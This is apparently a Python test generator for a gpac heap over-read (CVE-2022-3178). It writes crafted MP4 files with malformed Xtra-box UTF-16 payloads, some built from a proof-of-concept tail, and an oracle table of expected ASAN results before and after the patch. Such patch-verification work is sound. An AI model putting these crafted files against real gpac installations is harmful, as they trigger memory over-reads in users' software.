#!/usr/bin/env python3
"""Generate MP4 files that probe the Xtra-box UTF-16 over-read of gpac.cve-2022-3178.

Usage: python3 xtrau16_cases.py OUTDIR

Each file is a minimal ISO base media file: an `ftyp` box followed by one
`Xtra` box that holds a single WM/Xtra tag with a controllable name, a
property type (`prop_type`) and a property-value payload. gpac parses the
Xtra box in xtra_box_read() (src/isomedia/box_code_base.c) and, when the
file is dumped (MP4Box -diso), xtra_box_dump() (src/isomedia/box_dump.c)
reads a prop_type==0 payload as a UTF-16 string with gf_utf8_wcslen(),
which scans 16-bit values at even byte offsets until it reads a zero short.

The reported over-read happens when the payload length is odd and the last
payload byte is non-zero and no earlier even-offset 16-bit value is zero:
the base build allocates payload+2 bytes and zeroes the last two, so the
terminating zero short falls at an odd offset and the even-aligned scan
reads one byte past the allocation. The developer patch allocates payload+3
and zeroes three bytes, so a zero short always sits at an even offset inside
the allocation.

A tag with the budget consumed exactly is built so the Xtra box holds one
tag and ends cleanly: box payload = 18 + name_size + payload_size, the
tag_size field equals that payload, prop_size field = payload_size + 6.

OUTDIR/expected.tsv is the oracle, derived from the mechanism, with the
expected result class on the base build and on the developer-patch build.
"""
import struct
import sys
from pathlib import Path

NAME = b"probe/name!!"  # 12 bytes, no zero byte

# Trailing bytes copied verbatim from the PoC (/testcase/poc1_hbo.dat offset 84
# onward, everything after its Xtra box): a complete moof box followed by
# further partial boxes ending in an incomplete box. They make MP4Box open the
# file in dump mode as incomplete-but-parsed, so the already-parsed Xtra box is
# dumped (and over-read) instead of the open failing outright, exactly as in the
# PoC. The tail is independent of the Xtra box that precedes it.
POC_TAIL = bytes.fromhex(
    "000000186d6f6f6600000000000000010000000c000000010000006063747473"
    "000011000000000a000000010000000200000000000000010000000400000001"
    "0500000100000018667479706d703432012a007e6d70343269736f6d00000008"
    "66726518667479706d703432012a0000000000000018ffff0000003c76776964"
    "703432690000010000010000110001000000600018667479706d703432012a00"
    "000000000000020950000000fedaa659110000000209500000000b0100020950")


def box(typ, payload):
    return struct.pack(">I", 8 + len(payload)) + typ + payload


def xtra_tag(name, prop_type, payload):
    name_size = len(name)
    payload_size = len(payload)
    box_payload_len = 18 + name_size + payload_size
    tag_size = box_payload_len  # so the final tag_size accounting reaches 0
    prop_size_field = payload_size + 6
    b = b""
    b += struct.pack(">i", tag_size)
    b += struct.pack(">I", name_size)
    b += name
    b += struct.pack(">I", 0)              # flags
    b += struct.pack(">I", prop_size_field)
    b += struct.pack(">H", prop_type)
    b += payload
    assert len(b) == box_payload_len, (len(b), box_payload_len)
    return b


def mp4(prop_type, payload):
    ftyp = box(b"ftyp", b"mp42" + struct.pack(">I", 0) + b"mp42isom")
    xtra = box(b"Xtra", xtra_tag(NAME, prop_type, payload))
    return ftyp + xtra + POC_TAIL


def over_read(prop_type, payload):
    """Return True if the base build over-reads on this payload (the oracle)."""
    if prop_type != 0:
        return False  # hex-dump branch, no wcslen
    n = len(payload)
    # emulate the even-offset 16-bit scan over payload followed by two zero bytes
    data = payload + b"\x00\x00"
    off = 0
    while off + 1 < len(data):
        val = data[off] | (data[off + 1] << 8)
        if val == 0:
            return False  # terminated in bounds
        off += 2
    # off == len(data)-1 (odd payload): next short reads data[off] and one byte
    # past the +2 allocation -> over-read of 1 byte
    return off == len(data) - 1


def expected(prop_type, payload):
    return "ASAN" if over_read(prop_type, payload) else "OK"


def main():
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)
    cases = []

    # 1. neighbouring payload sizes 0..17, prop_type 0, all 'A' bytes (no zero
    #    short anywhere, last byte non-zero): odd sizes over-read, even safe.
    for n in range(0, 18):
        cases.append((f"size_n{n:02d}", 0, b"A" * n))

    # 2. odd sizes with the last payload byte zero: the terminating short at
    #    the odd offset is zero in bounds, so no over-read even at base.
    for n in (1, 7, 15):
        cases.append((f"lastzero_n{n:02d}", 0, b"A" * (n - 1) + b"\x00"))

    # 3. odd sizes with a zero 16-bit value early in the payload: the scan
    #    stops in bounds before the end.
    for n in (7, 15):
        pay = bytearray(b"A" * n)
        pay[2] = 0
        pay[3] = 0
        cases.append((f"earlyzero_n{n:02d}", 0, bytes(pay)))

    # 4. non-zero prop_type (hex-dump branch) at odd sizes: no wcslen, safe.
    for n in (1, 15):
        cases.append((f"hextype_n{n:02d}", 3, b"A" * n))

    rows = []
    for name, pt, pay in cases:
        data = mp4(pt, pay)
        (outdir / f"{name}.dat").write_bytes(data)
        rows.append((name, pt, len(pay), expected(pt, pay)))

    with (outdir / "expected.tsv").open("w") as f:
        f.write("case\tprop_type\tpayload\texpected_base\texpected_after\n")
        for name, pt, n, exp in rows:
            f.write(f"{name}\t{pt}\t{n}\t{exp}\tOK\n")
    print(f"wrote {len(rows)} cases to {outdir}")
    for name, pt, n, exp in rows:
        print(f"  {name:16s} prop_type={pt} payload={n:2d} base={exp}")


if __name__ == "__main__":
    main()
